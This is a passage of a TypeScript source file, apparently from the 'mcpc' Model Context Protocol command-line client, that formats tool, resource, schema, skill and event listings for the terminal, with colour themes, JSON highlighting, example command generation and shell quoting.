/**
 * Output formatting for CLI
 * Supports both human-readable and JSON output modes
 */

import chalk from 'chalk';
import type {
  CompleteRequestParams,
  CompleteResult,
  DiscoverResult,
  GetPromptResult,
  Implementation,
  PromptMessage,
  ContentBlock,
  ReadResourceResult,
  ServerCapabilities,
} from '@modelcontextprotocol/client';
import type { OutputMode } from '../lib/index.js';
import type {
  Tool,
  Resource,
  ResourceTemplate,
  Prompt,
  SessionData,
  ServerDetails,
  AnyTask,
  TaskStatus,
  CallToolResult,
  ResourceSubscriptionEntry,
  EventSubscriptionEntry,
  TransportKind,
  Skill,
  EventDescriptor,
  EventOccurrence,
} from '../lib/types.js';
import { isExtensionTask } from '../lib/types.js';
import type { DecodedResourceContent } from '../lib/resource-content.js';
import { extractAllTextContent } from './tool-result.js';
import { isSessionCommandSupported } from './session-commands.js';
import { getSession } from '../lib/sessions.js';
import { getBridgeLogPath } from '../lib/log-reader.js';
import { RpcError } from '../lib/errors.js';
import { formatHostPort } from '../lib/utils.js';
import { formatUsdc, usdToAtomic } from '../lib/x402/budget.js';
import { isModernProtocolVersion, SERVER_INFO_META_KEY } from '../core/protocol.js';
import {
  findMcpExtension,
  declaredExtensionSettings,
  SKILLS_EXTENSION_KEY,
  TASKS_EXTENSION_KEY,
  EVENTS_EXTENSION_KEY,
} from '../core/extensions.js';

// Re-export for external use
export { extractAllTextContent } from './tool-result.js';

/**
 * Convert HSL to RGB hex color
 */
function hslToHex(h: number, s: number, l: number): string {
  s /= 100;
  l /= 100;
  const a = s * Math.min(l, 1 - l);
  const f = (n: number): string => {
    const k = (n + h / 30) % 12;
    const color = l - a * Math.max(Math.min(k - 3, 9 - k, 1), -1);
    return Math.round(255 * color)
      .toString(16)
      .padStart(2, '0');
  };
  return `#${f(0)}${f(8)}${f(4)}`;
}

// SF rainbow palette: a prism caught in clear coastal light.
// Hues run from Golden Gate Bridge vermillion (12°) to soft violet (282°),
// at a vivid saturation (78%) kept at high lightness (62%) so the colors stay
// rich and punchy without getting harsh against a dark terminal.
const RAINBOW_HUE_START = 12;
const RAINBOW_HUE_SPAN = 270;
const RAINBOW_SATURATION = 78;
const RAINBOW_LIGHTNESS = 62;

const themeHex = (hue: number): string => hslToHex(hue, RAINBOW_SATURATION, RAINBOW_LIGHTNESS);

/**
 * Themed colors sampled from the same gradient as `rainbow()` so all CLI
 * output shares the soft, fog-filtered palette shown in `mcpc --help`.
 */
export const theme = {
  red: chalk.hex(themeHex(12)), // vermillion (rainbow start)
  yellow: chalk.hex(themeHex(60)),
  // Green is kept a touch deeper than the rainbow so "● live" reads as vivid.
  green: chalk.hex(hslToHex(135, 80, 50)),
  cyan: chalk.hex(themeHex(190)),
  blue: chalk.hex(themeHex(230)),
  magenta: chalk.hex(themeHex(282)), // violet (rainbow end)
};

/** Use the same token palette for real JSON and lexical help examples. */
function colorJsonToken(text: string, kind: 'key' | 'string' | 'literal' | 'number'): string {
  switch (kind) {
    case 'key':
      return theme.cyan(text);
    case 'string':
      return theme.green(text);
    case 'literal':
      return theme.magenta(text);
    case 'number':
      return theme.yellow(text);
  }
}

/** Color JSON and abbreviated help shapes without parsing or changing any characters. */
function colorJsonExample(text: string): string {
  const stack: { object: boolean; key: boolean }[] = [];
  return text.replace(
    /"(?:\\.|[^"\\])*"|\.\.\.|[A-Za-z_$][\w$.-]*\??|-?\d+(?:\.\d+)?(?:[eE][+-]?\d+)?|[{}[\]:,]|\s+|./g,
    (token) => {
      const parent = stack.at(-1);
      if (token === '{' || token === '[') {
        stack.push({ object: token === '{', key: token === '{' });
      } else if (token === '}' || token === ']') {
        stack.pop();
      } else if (token === ':' && parent?.object) {
        parent.key = false;
      } else if (token === ',' && parent?.object) {
        parent.key = true;
      } else if (token.startsWith('"')) {
        return colorJsonToken(token, parent?.object && parent.key ? 'key' : 'string');
      } else if (/^(true|false|null)$/.test(token)) {
        return colorJsonToken(token, 'literal');
      } else if (/^-?\d/.test(token)) {
        return colorJsonToken(token, 'number');
      } else if (parent?.object && parent.key && /^[A-Za-z_$]/.test(token)) {
        parent.key = false;
        return colorJsonToken(token, 'key');
      }
      return token;
    }
  );
}

/** Mark an authored example command; shell-quoted JSON keeps the JSON token palette. */
export function commandExample(text: string): string {
  const parts: string[] = [];
  let offset = 0;
  for (const match of text.matchAll(/'([[{][^'\n]*[\]}])'/g)) {
    parts.push(theme.cyan(text.slice(offset, match.index)));
    parts.push("'" + colorJsonExample(match[1] ?? '') + "'");
    offset = match.index + match[0].length;
  }
  parts.push(theme.cyan(text.slice(offset)));
  return parts.join('');
}

/** The dim variant of authored example commands for human next-step hints. */
export function commandHint(text: string): string {
  return chalk.dim(commandExample(text));
}

/** Style only paired, single-line, previously unstyled inline code. */
export function styleInlineCode(text: string): string {
  return text.replace(/`([^`\n\r]+)`/g, (span, content: string) => {
    if (/[\n\r]/.test(content) || content.includes('\x1b')) return span;
    const colored = /^[[{]/.test(content) ? colorJsonExample(content) : theme.cyan(content);
    return grayBacktick() + colored + grayBacktick();
  });
}

/**
 * Apply the soft rainbow gradient across each character of a string.
 */
export function rainbow(text: string): string {
  const len = text.length;
  if (len === 0) return text;
  if (len === 1) return chalk.hex(themeHex(RAINBOW_HUE_START))(text);

  return text
    .split('')
    .map((char, i) => {
      const hue = RAINBOW_HUE_START + (i / (len - 1)) * RAINBOW_HUE_SPAN;
      return chalk.hex(themeHex(hue))(char);
    })
    .join('');
}

/**
 * Options for formatting output
 */
export interface FormatOptions {
  /** Show full details (for tools-list, shows complete input schema) */
  full?: boolean;
  /** Session name for contextual hints (e.g. @apify) */
  sessionName?: string;
  /** Truncate human-mode output to this many characters */
  maxChars?: number;
}

/**
 * Format output based on the specified mode
 * Human mode output always ends with a newline for visual separation
 */
export function formatOutput(
  data: unknown,
  mode: OutputMode = 'human',
  options?: FormatOptions
): string {
  if (mode === 'json') {
    return formatJson(data);
  }
  let output = formatHuman(data, options);
  // Ensure trailing newline for visual separation in shell (unless ends with code block)
  if (!output.endsWith('````') && !output.endsWith('\n')) {
    output += '\n';
  }
  if (options?.maxChars) {
    output = truncateOutput(output, options.maxChars);
  }
  return output;
}

/**
 * Format data as JSON with optional syntax highlighting
 * Highlighting only applies when outputting to a TTY (not when piping)
 */
export function formatJson(data: unknown): string {
  const json = JSON.stringify(data, null, 2);

  // Only apply syntax highlighting if outputting to a TTY
  if (!process.stdout.isTTY) {
    return json;
  }

  return highlightJson(json);
}

/**
 * Apply syntax highlighting to JSON string
 */
function highlightJson(json: string): string {
  // Match JSON tokens and apply colors
  return json.replace(
    /("(?:\\.|[^"\\])*")\s*:|("(?:\\.|[^"\\])*")|(\b(?:true|false|null)\b)|(-?\d+(?:\.\d+)?(?:[eE][+-]?\d+)?)/g,
    (
      match,
      key: string | undefined,
      str: string | undefined,
      bool: string | undefined,
      num: string | undefined
    ) => {
      if (key) {
        // Object key (includes the quotes and colon)
        return colorJsonToken(key, 'key') + ':';
      }
      if (str) {
        // String value
        return colorJsonToken(str, 'string');
      }
      if (bool) {
        // Boolean or null
        return colorJsonToken(bool, 'literal');
      }
      if (num) {
        // Number
        return colorJsonToken(num, 'number');
      }
      return match;
    }
  );
}

/**
 * Format data for human-readable output
 */
export function formatHuman(data: unknown, options?: FormatOptions): string {
  if (data === null || data === undefined) {
    return chalk.gray('(no data)');
  }

  // Check if this is a tool call result whose `content` is an array of only
  // `type: "text"` items. If so, render just the texts wrapped in quadruple
  // backticks so the content is unambiguously quoted (and skip any
  // `structuredContent` — the texts are the canonical view).
  const textContent = extractAllTextContent(data);
  if (textContent !== undefined) {
    return `${chalk.gray('````')}\n${textContent}\n${chalk.gray('````')}`;
  }

  // Handle different data types
  if (Array.isArray(data)) {
    if (data.length === 0) {
      return chalk.gray('(empty list)');
    }

    // Try to detect what kind of array this is
    const first = data[0];
    if (first && typeof first === 'object') {
      if ('name' in first && 'inputSchema' in first) {
        return formatTools(data as Tool[], options);
      }
      if ('uriTemplate' in first) {
        return formatResourceTemplates(data as ResourceTemplate[]);
      }
      if ('uri' in first) {
        return formatResources(data as Resource[]);
      }
      // Prompts come last: `arguments` is optional, so only `name` identifies them
      if ('name' in first) {
        return formatPrompts(data as Prompt[]);
      }
    }

    // Generic array formatting
    return data.map((item) => formatHuman(item)).join('\n');
  }

  if (typeof data === 'object') {
    // Check if this is a GetPromptResult (has messages array with role/content)
    if (isPromptResult(data)) {
      return formatPromptResult(data);
    }
    return formatObject(data as Record<string, unknown>);
  }

  // Primitive types (string, number, boolean, bigint, symbol)
  if (typeof data === 'string' || typeof data === 'number' || typeof data === 'boolean') {
    return String(data);
  }

  // Fallback for other primitive types
  return JSON.stringify(data);
}

/**
 * Format tool annotations as a compact string
 */
export function formatToolAnnotations(annotations: Tool['annotations']): string | null {
  if (!annotations) return null;

  const parts: string[] = [];

  // Add title if different from name (will be shown separately)
  // readOnlyHint and destructiveHint
  if (annotations.readOnlyHint === true) {
    parts.push('read-only');
  } else if (annotations.destructiveHint === true) {
    parts.push(theme.red('destructive'));
  }

  // idempotentHint
  if (annotations.idempotentHint === true) {
    parts.push('idempotent');
  }

  // openWorldHint
  if (annotations.openWorldHint === true) {
    parts.push('open-world');
  }

  return parts.length > 0 ? parts.join(', ') : null;
}

/**
 * Get the task support mode for a tool ('required', 'optional', or undefined)
 */
export function getToolTaskSupport(tool: Tool): string | undefined {
  const toolAny = tool as Record<string, unknown>;
  const execution = toolAny.execution as Record<string, unknown> | undefined;
  return execution?.taskSupport as string | undefined;
}

/**
 * Format tool hints: annotations + task support mode.
 * Returns a string like "destructive, open-world, task:required" or null if empty.
 */
export function formatToolHints(tool: Tool): string | null {
  const parts: string[] = [];

  const annotationsStr = formatToolAnnotations(tool.annotations);
  if (annotationsStr) parts.push(annotationsStr);

  const taskSupport = getToolTaskSupport(tool);
  if (taskSupport && taskSupport !== 'forbidden') parts.push(`task:${taskSupport}`);

  return parts.length > 0 ? parts.join(', ') : null;
}

/**
 * Convert a JSON Schema type definition to a simplified type string
 * e.g., { type: 'string' } -> 'string'
 *       { type: 'array', items: { type: 'number' } } -> 'array<number>'
 *       { type: ['string', 'null'] } -> 'string | null'
 */
export function formatSchemaType(schema: Record<string, unknown>): string {
  if (!schema || typeof schema !== 'object') {
    return 'any';
  }

  const schemaType = schema.type;

  // Handle union types (e.g., ['string', 'null'])
  if (Array.isArray(schemaType)) {
    return schemaType.join(' | ');
  }

  // Handle array type with items
  if (schemaType === 'array' && schema.items) {
    const items = schema.items as Record<string, unknown>;
    const itemType = formatSchemaType(items);
    return `array<${itemType}>`;
  }

  // Handle object type with properties (nested object)
  if (schemaType === 'object' && schema.properties) {
    return 'object';
  }

  // Handle enum
  if (schema.enum && Array.isArray(schema.enum)) {
    const enumValues = schema.enum as unknown[];
    if (enumValues.length <= 5) {
      return enumValues.map((v) => JSON.stringify(v)).join(' | ');
    }
    return `enum(${enumValues.length} values)`;
  }

  // Handle oneOf/anyOf
  if (schema.oneOf && Array.isArray(schema.oneOf)) {
    const types = (schema.oneOf as Record<string, unknown>[]).map(formatSchemaType);
    return types.join(' | ');
  }
  if (schema.anyOf && Array.isArray(schema.anyOf)) {
    const types = (schema.anyOf as Record<string, unknown>[]).map(formatSchemaType);
    return types.join(' | ');
  }

  // Simple type
  if (typeof schemaType === 'string') {
    return schemaType;
  }

  return 'any';
}

/**
 * Format backticks in gray color for subtle Markdown-like display
 */
export function grayBacktick(): string {
  return chalk.gray('`');
}

/**
 * Wrap text in gray backticks with cyan coloring for code-like terms
 * Used for tool names, argument names, and other identifiers
 */
export function inBackticks(text: string): string {
  return `${grayBacktick()}${theme.cyan(text)}${grayBacktick()}`;
}

/**
 * Format a JSON Schema as simplified human-readable args
 * Returns lines like:
 *   * `path`: string [required] - description
 *   * `tail`: number - If provided, returns only the last N lines
 */
export function formatSimplifiedArgs(
  schema: Record<string, unknown>,
  indent: string = ''
): string[] {
  const lines: string[] = [];

  const bullet = chalk.dim('*');

  if (!schema || typeof schema !== 'object') {
    lines.push(`${indent}${bullet} ${chalk.gray('(none)')}`);
    return lines;
  }

  const properties = schema.properties as Record<string, Record<string, unknown>> | undefined;
  const required = (schema.required as string[]) || [];

  if (!properties || Object.keys(properties).length === 0) {
    lines.push(`${indent}${bullet} ${chalk.gray('(none)')}`);
    return lines;
  }

  for (const [name, propSchema] of Object.entries(properties)) {
    const typeStr = formatSchemaType(propSchema);
    const isRequired = required.includes(name);
    const description = propSchema.description as string | undefined;
    const defaultValue = propSchema.default;

    // Build the line: * `name`: type [required] (default: value) - description
    let line = `${indent}${bullet} ${inBackticks(name)}: ${theme.yellow(typeStr)}`;

    if (isRequired) {
      line += ` ${theme.red('[required]')}`;
    }

    if (defaultValue !== undefined) {
      line += chalk.dim(` (default: ${JSON.stringify(defaultValue)})`);
    }

    if (description) {
      line += ` ${chalk.dim('-')} ${description}`;
    }

    lines.push(line);
  }

  return lines;
}

/**
 * Format a list of tools
 * Default: compact format for quick scanning
 * With full option: detailed format with complete input schema
 */
export function formatTools(tools: Tool[], options?: FormatOptions): string {
  if (options?.full) {
    return formatToolsFull(tools);
  }
  return formatToolsCompact(tools, options);
}

/**
 * Convert a full JSON Schema type to a short abbreviation for inline display.
 * e.g., 'string' -> 'str', 'object' -> 'obj', 'array<string>' -> '[str]'
 */
export function shortType(schema: Record<string, unknown>): string {
  if (!schema || typeof schema !== 'object') return 'any';

  const schemaType = schema.type;

  // Handle array type with items → [itemType]
  if (schemaType === 'array' && schema.items) {
    const itemShort = shortType(schema.items as Record<string, unknown>);
    return `[${itemShort}]`;
  }
  // Handle array without items
  if (schemaType === 'array') return '[any]';

  // Handle union types (e.g., ['string', 'null'])
  if (Array.isArray(schemaType)) {
    const filtered = schemaType.filter((t) => t !== 'null');
    if (filtered.length === 1) return shortTypeName(filtered[0] as string);
    return filtered.map((t) => shortTypeName(t as string)).join(' | ');
  }

  // Handle enum
  if (schema.enum && Array.isArray(schema.enum)) return 'enum';

  // Simple type
  if (typeof schemaType === 'string') return shortTypeName(schemaType);

  return 'any';
}

const SHORT_TYPE_MAP: Record<string, string> = {
  string: 'str',
  number: 'num',
  integer: 'int',
  boolean: 'bool',
  object: 'obj',
  array: '[any]',
};

function shortTypeName(type: string): string {
  return SHORT_TYPE_MAP[type] || type;
}

/**
 * Format inline parameter signature for tool summary.
 * Shows at most 3 params (required first, then optional in declaration order).
 * Uses short type names (str, num, obj, bool, [str]).
 */
export function formatToolParamsInline(schema: Record<string, unknown>): string {
  const properties = schema?.properties as Record<string, Record<string, unknown>> | undefined;
  if (!properties || Object.keys(properties).length === 0) return '()';

  const requiredNames = (schema.required as string[]) || [];
  const allNames = Object.keys(properties);

  // Build ordered list: required params first (in declaration order), then optional (in declaration order)
  const ordered: { name: string; required: boolean }[] = [];
  const requiredInOrder = allNames.filter((n) => requiredNames.includes(n));
  const optionalInOrder = allNames.filter((n) => !requiredNames.includes(n));
  for (const name of requiredInOrder) ordered.push({ name, required: true });
  for (const name of optionalInOrder) ordered.push({ name, required: false });

  const MAX_SHOWN = 3;
  const shown = ordered.slice(0, MAX_SHOWN);
  const hidden = ordered.length - shown.length;

  const paramStrings: string[] = shown.map(({ name, required }) => {
    const typeStr = shortType(properties[name] ?? {});
    return required ? `${name}:${typeStr}` : `${name}?:${typeStr}`;
  });

  if (hidden > 0) {
    paramStrings.push('\u2026');
  }

  return `(${paramStrings.join(', ')})`;
}

/**
 * Format tools summary list (shared by compact and full modes)
 * Format: * `tool_name(params)` [annotations]
 */
/**
 * Format a single tool as a compact bullet line: * `tool_name (params)` [annotations]
 */
export function formatToolLine(tool: Tool): string {
  const bullet = chalk.dim('*');
  const params = formatToolParamsInline(tool.inputSchema);
  const hintsStr = formatToolHints(tool);
  const suffix = hintsStr ? ` ${chalk.gray(`[${hintsStr}]`)}` : '';
  return `${bullet} ${grayBacktick()}${theme.cyan(tool.name)} ${params}${grayBacktick()}${suffix}`;
}

function formatToolsSummary(tools: Tool[]): string[] {
  const lines: string[] = [];

  // Header with tool count
  lines.push(chalk.bold(`Tools (${tools.length}):`));

  // Summary list of tools
  for (const tool of tools) {
    lines.push(formatToolLine(tool));
  }

  return lines;
}

/**
 * Format tools in compact form (just the summary list)
 */
function formatToolsCompact(tools: Tool[], options?: FormatOptions): string {
  const lines = formatToolsSummary(tools);

  // Footer hint
  const session = options?.sessionName ? `${options.sessionName} ` : '';
  lines.push('');
  lines.push(
    styleInlineCode(
      `Before calling a tool, get its full details and schema by running: \`mcpc ${session}tools-get <name>\``
    )
  );
  lines.push(
    styleInlineCode(`To get full details for all tools, run: \`mcpc ${session}tools-list --full\``)
  );

  return lines.join('\n');
}

/**
 * Format tools with full details (summary + detailed view for each tool)
 */
function formatToolsFull(tools: Tool[]): string {
  const lines = formatToolsSummary(tools);

  // Detailed view for each tool with separators
  for (const tool of tools) {
    lines.push('');
    lines.push(chalk.dim('---'));
    lines.push(formatToolDetail(tool));
  }

  return lines.join('\n');
}

/**
 * Format a single tool with details (Markdown-like display)
 */
export function formatToolDetail(tool: Tool): string {
  const lines: string[] = [];

  // Title from annotations (if present) - shown as heading above tool name
  const title = tool.annotations?.title;
  if (title) {
    lines.push(chalk.bold(`# ${title}`));
  }

  // Tool header: Tool: `name` [hints]
  const hintsStr = formatToolHints(tool);
  const hintsSuffix = hintsStr ? ` ${chalk.gray(`[${hintsStr}]`)}` : '';
  lines.push(`${chalk.bold('Tool:')} ${inBackticks(tool.name)}${hintsSuffix}`);

  // Input args
  lines.push('');
  lines.push(chalk.bold('Input:'));
  const inputArgs = formatSimplifiedArgs(tool.inputSchema, '');
  lines.push(...inputArgs);

  // Output schema (if present)
  if ('outputSchema' in tool && tool.outputSchema) {
    lines.push('');
    lines.push(chalk.bold('Output:'));
    const outputArgs = formatSimplifiedArgs(tool.outputSchema, '');
    lines.push(...outputArgs);
  }

  // Description in code block
  const description = (tool.description || '').trim();
  if (description) {
    lines.push('');
    lines.push(chalk.bold('Description:'));
    lines.push(chalk.gray('````'));
    lines.push(description);
    lines.push(chalk.gray('````'));
  }

  return lines.join('\n');
}

/**
 * Generate an example placeholder value for a JSON Schema property.
 * Uses the default value if available, otherwise a reasonable placeholder.
 */
function exampleValue(
  propSchema: Record<string, unknown>,
  rootSchema?: Record<string, unknown>,
  depth = 0
): string {
  // Use default value if available
  if (propSchema.default !== undefined) {
    return JSON.stringify(propSchema.default);
  }
  if (propSchema.const !== undefined) {
    return JSON.stringify(propSchema.const);
  }

  // Use first enum value if available
  if (propSchema.enum && Array.isArray(propSchema.enum) && propSchema.enum.length > 0) {
    return JSON.stringify(propSchema.enum[0]);
  }

  // Nested schemas are followed only so deep, so a recursive $ref cannot loop forever
  const canRecurse = depth < MAX_EXAMPLE_DEPTH;
  const recurse = (schema: unknown): string =>
    exampleValue(asSchema(schema) ?? {}, rootSchema, depth + 1);

  // Local references like '#/$defs/Item', as emitted by Pydantic and zod
  if (typeof propSchema.$ref === 'string' && canRecurse) {
    const target = resolveLocalRef(propSchema.$ref, rootSchema);
    if (target) return recurse(target);
  }

  // anyOf/oneOf, e.g. Pydantic's Optional[...]: use the first non-null branch
  const variants = propSchema.anyOf ?? propSchema.oneOf;
  if (Array.isArray(variants)) {
    const variant = variants.find((v) => asSchema(v)?.type !== 'null');
    if (variant) return exampleValue(asSchema(variant) ?? {}, rootSchema, depth);
  }

  // Union types like ['string', 'null'] are reduced to their most likely member
  let schemaType = propSchema.type;
  if (Array.isArray(schemaType)) {
    schemaType = ['string', 'number', 'integer', 'boolean', 'array', 'object'].find((t) =>
      (schemaType as unknown[]).includes(t)
    );
  }

  if (schemaType === 'string') return '"something"';
  if (schemaType === 'number') return '1';
  if (schemaType === 'integer') {
    // Respect minimum if set
    const min = propSchema.minimum as number | undefined;
    return String(min ?? 1);
  }
  if (schemaType === 'boolean') return 'true';
  if (schemaType === 'array') {
    if (!canRecurse) return '[]';
    // Tuples: draft 2020-12 `prefixItems`, or the older array form of `items`
    const tuple = Array.isArray(propSchema.prefixItems) ? propSchema.prefixItems : propSchema.items;
    if (Array.isArray(tuple)) return `[${tuple.map(recurse).join(',')}]`;
    if (asSchema(propSchema.items)) return `[${recurse(propSchema.items)}]`;
    return '[]';
  }
  if (schemaType === 'object') {
    if (!canRecurse) return '{}';
    // Fill in required properties only, so the example passes validation but stays short
    const properties = asSchema(propSchema.properties) ?? {};
    const required = Array.isArray(propSchema.required) ? propSchema.required : [];
    const entries = required
      .filter((name): name is string => typeof name === 'string' && name in properties)
      .map((name) => `${JSON.stringify(name)}:${recurse(properties[name])}`);
    return `{${entries.join(',')}}`;
  }

  return '"something"';
}

const MAX_EXAMPLE_DEPTH = 5;

function asSchema(value: unknown): Record<string, unknown> | undefined {
  return value && typeof value === 'object' && !Array.isArray(value)
    ? (value as Record<string, unknown>)
    : undefined;
}

/**
 * Resolve a same-document JSON pointer reference (e.g. '#/$defs/Item') against the root schema.
 */
function resolveLocalRef(
  ref: string,
  rootSchema: Record<string, unknown> | undefined
): Record<string, unknown> | undefined {
  if (!ref.startsWith('#/')) return undefined;
  let node: unknown = rootSchema;
  for (const segment of ref.slice(2).split('/')) {
    const key = segment.replace(/~1/g, '/').replace(/~0/g, '~');
    node = asSchema(node)?.[key];
  }
  return asSchema(node);
}

/**
 * Quote one shell word for a command mcpc suggests, so that it can be copy-pasted into a
 * POSIX shell verbatim and still round-trip through the parser.
 *
 * Without this, values like `["markdown"]` lose their inner quotes to shell
 * word-splitting and reach mcpc as `[markdown]`, which is not valid JSON.
 */
export function shellQuote(word: string): string {
  // Numbers, booleans, null, and simple identifier-like tokens are safe as-is.
  if (/^[a-zA-Z0-9_.+:=/-]+$/.test(word)) {
    return word;
  }
  // Single-quote the value, escaping any embedded single quotes using the
  // POSIX-portable `'\''` trick.
  return `'${word.replace(/'/g, `'\\''`)}'`;
}

/**
 * Example `key:=value` arguments for an input schema: all required ones, then optional
 * ones up to 3 in total. Empty when the schema has no properties.
 */
function exampleArgs(schema: Record<string, unknown> | undefined): string[] {
  const properties = schema?.properties as Record<string, Record<string, unknown>> | undefined;
  if (!properties) return [];

  const requiredNames = (schema?.required as string[]) || [];
  const allNames = Object.keys(properties);
  const optionalNames = allNames.filter((n) => !requiredNames.includes(n));
  const params = allNames.filter((n) => requiredNames.includes(n));

  const MAX_EXAMPLE_PARAMS = 3;
  params.push(...optionalNames.slice(0, Math.max(0, MAX_EXAMPLE_PARAMS - params.length)));

  return params.map(
    (name) => `${name}:=${shellQuote(exampleValue(properties[name] ?? {}, schema))}`
  );
}

/**
 * Format a tools-call usage example for a tool, showing how to invoke it.
 * Shows required params first, then fills with optional params up to 3 total.
 */
export function formatToolCallExample(tool: Tool, sessionName?: string): string | null {
  const session = sessionName || '<@session>';

  // Build --task flag based on task support
  const taskSupport = getToolTaskSupport(tool);
  const taskFlag =
    taskSupport === 'required' ? ' --task' : taskSupport === 'optional' ? ' [--task]' : '';

  const args = exampleArgs(tool.inputSchema).map((arg) => ` ${arg}`);
  const cmd = `mcpc ${session} tools-call ${tool.name}${args.join('')}${taskFlag}`;
  const bullet = chalk.dim('*');
  return `${chalk.bold('Call example:')}\n${bullet} ${grayBacktick()}${commandExample(cmd)}${grayBacktick()}`;
}

/**
 * Format time ago in human-friendly way
 */
export function formatTimeAgo(isoDate: string | undefined): string {
  if (!isoDate) return '';

  const date = new Date(isoDate);
  const now = new Date();
  const diffMillis = now.getTime() - date.getTime();
  const diffSecs = Math.floor(diffMillis / 1000);
  const diffMins = Math.floor(diffSecs / 60);
  const diffHours = Math.floor(diffMins / 60);
  const diffDays = Math.floor(diffHours / 24);

  if (diffSecs < 60) return 'just now';
  if (diffMins < 60) return `${diffMins}m ago`;
  if (diffHours < 24) return `${diffHours}h ago`;
  if (diffDays === 1) return 'yesterday';
  if (diffDays < 7) return `${diffDays} days ago`;
  if (diffDays < 30) {
    const weeks = Math.floor(diffDays / 7);
    return `${weeks} ${weeks === 1 ? 'week' : 'weeks'} ago`;
  }
  const months = Math.floor(diffDays / 30);
  return `${months} ${months === 1 ? 'month' : 'months'} ago`;
}

/**
 * Format a list of resources with Markdown-like display
 */
export function formatResources(resources: Resource[]): string {
  const lines: string[] = [];

  // Header with resource count
  lines.push(chalk.bold(`Resources (${resources.length}):`));

  // Summary list of resources
  const bullet = chalk.dim('*');
  for (const resource of resources) {
    lines.push(`${bullet} ${inBackticks(resource.uri)}`);
  }

  // Detailed view for each resource with separators
  for (const resource of resources) {
    lines.push('');
    lines.push(chalk.dim('---'));
    lines.push(formatResourceDetail(resource));
  }

  return lines.join('\n');
}

/**
 * Format a single resource with details (Markdown-like display)
 */
export function formatResourceDetail(resource: Resource): string {
  const lines: string[] = [];

  // Resource header: Resource: `uri`
  lines.push(`${chalk.bold('Resource:')} ${inBackticks(resource.uri)}`);

  // Name (if different from URI)
  if (resource.name) {
    lines.push(`${chalk.bold('Name:')} ${resource.name}`);
  }

  // MIME type
  if (resource.mimeType) {
    lines.push(`${chalk.bold('MIME type:')} ${theme.yellow(resource.mimeType)}`);
  }

  // Description in code block
  const description = (resource.description || '').trim();
  if (description) {
    lines.push('');
    lines.push(chalk.bold('Description:'));
    lines.push(chalk.gray('````'));
    lines.push(description);
    lines.push(chalk.gray('````'));
  }

  return lines.join('\n');
}

/**
 * Format a list of resource templates with Markdown-like display
 */
export function formatResourceTemplates(templates: ResourceTemplate[]): string {
  const lines: string[] = [];

  // Header with template count
  lines.push(chalk.bold(`Resource templates (${templates.length}):`));

  // Summary list of templates
  const bullet = chalk.dim('*');
  for (const template of templates) {
    lines.push(`${bullet} ${inBackticks(template.uriTemplate)}`);
  }

  // Detailed view for each template with separators
  for (const template of templates) {
    lines.push('');
    lines.push(chalk.dim('---'));
    lines.push(formatResourceTemplateDetail(template));
  }

  return lines.join('\n');
}

/**
 * Format a single resource template with details (Markdown-like display)
 */
export function formatResourceTemplateDetail(template: ResourceTemplate): string {
  const lines: string[] = [];

  // Template header: Template: `uriTemplate`
  lines.push(`${chalk.bold('Template:')} ${inBackticks(template.uriTemplate)}`);

  // Name (if present)
  if (template.name) {
    lines.push(`${chalk.bold('Name:')} ${template.name}`);
  }

  // MIME type
  if (template.mimeType) {
    lines.push(`${chalk.bold('MIME type:')} ${theme.yellow(template.mimeType)}`);
  }

  // Description in code block
  const description = (template.description || '').trim();
  if (description) {
    lines.push('');
    lines.push(chalk.bold('Description:'));
    lines.push(chalk.gray('````'));
    lines.push(description);
    lines.push(chalk.gray('````'));
  }

  return lines.join('\n');
}

/**
 * Format the contents of a `resources/read` result for human display
 * (the default `resources-read` view). Text content is shown in a fenced
 * block; binary (blob) content is summarized — never dumped to the terminal.
 */
export function formatResourceContents(
  requestedUri: string,
  result: ReadResourceResult,
  options?: { sessionName?: string; maxChars?: number }
): string {
  const lines: string[] = [];

  if (result.contents.length === 0) {
    lines.push(chalk.gray('(resource returned no contents)'));
  }

  result.contents.forEach((item, index) => {
    if (index > 0) {
      lines.push('');
      lines.push(chalk.dim('---'));
    }

    lines.push(`${chalk.bold('Resource:')} ${inBackticks(item.uri || requestedUri)}`);
    if (item.mimeType) {
      lines.push(`${chalk.bold('MIME type:')} ${theme.yellow(item.mimeType)}`);
    }

    if ('text' in item && typeof item.text === 'string') {
      lines.push('');
      lines.push(chalk.gray('````'));
      lines.push(item.text);
      lines.push(chalk.gray('````'));
    } else if ('blob' in item && typeof item.blob === 'string') {
      const bytes = Buffer.from(item.blob, 'base64').length;
      const target = options?.sessionName || '<@session>';
      lines.push(`${chalk.bold('Size:')} ${bytes} bytes (binary)`);
      lines.push('');
      lines.push(chalk.gray('(binary content not shown)'));
      lines.push(
        chalk.dim(
          `↳ save to a file: ${commandHint(`mcpc ${target} resources-read ${quoteShellArg(item.uri || requestedUri)} -o <file>`)}`
        )
      );
    } else {
      lines.push(chalk.gray('(no content)'));
    }
  });

  let output = lines.join('\n');
  if (options?.maxChars) {
    output = truncateOutput(output, options.maxChars);
  }
  return output;
}

/**
 * Human-readable byte size for skill manifests: `2.3 KB`, `18.0 KB`, `1.2 MB`.
 */
function formatByteSize(bytes: number): string {
  if (bytes < 1024) return `${bytes} B`;
  if (bytes < 1024 * 1024) return `${(bytes / 1024).toFixed(1)} KB`;
  return `${(bytes / (1024 * 1024)).toFixed(1)} MB`;
}

/**
 * One line describing a skill's file manifest: how many files it has and how much they
 * weigh, or that the skill is generated and publishes no manifest at all.
 */
function formatManifestSummary(skill: Skill): string {
  if (skill.resources === 'dynamic') return 'dynamic, no digests published';
  const count = skill.resources.length;
  const bytes = skill.resources.reduce((total, file) => total + file.size, 0);
  return `${count} ${count === 1 ? 'file' : 'files'}, ${formatByteSize(bytes)}`;
}

/** `* `name (args)`` line for an event type, marked when the server can send it to a webhook. */
function formatEventTypeLine(event: EventDescriptor): string {
  const isWebhookOnly = event.delivery.every((mode) => mode === 'webhook');
  const mark = isWebhookOnly
    ? '[webhook only]'
    : event.delivery.includes('webhook')
      ? '[webhook]'
      : undefined;
  const suffix = mark ? ` ${chalk.gray(mark)}` : '';
  const params = formatToolParamsInline(event.inputSchema);
  return `${chalk.dim('*')} ${grayBacktick()}${theme.cyan(event.name)} ${params}${grayBacktick()}${suffix}`;
}

/** Format one event type with its arguments, payload and description. */
export function formatEventTypeDetail(event: EventDescriptor): string {
  const lines = [
    `${chalk.bold('Event:')} ${inBackticks(event.name)}`,
    '',
    chalk.bold('Input:'),
    ...formatSimplifiedArgs(event.inputSchema),
    '',
    chalk.bold('Payload:'),
    ...formatSimplifiedArgs(event.payloadSchema),
  ];
  if (event.description) {
    lines.push('', chalk.bold('Description:'));
    lines.push(chalk.gray('````'), event.description, chalk.gray('````'));
  }
  return lines.join('\n');
}

/** Example commands that get events of one type. */
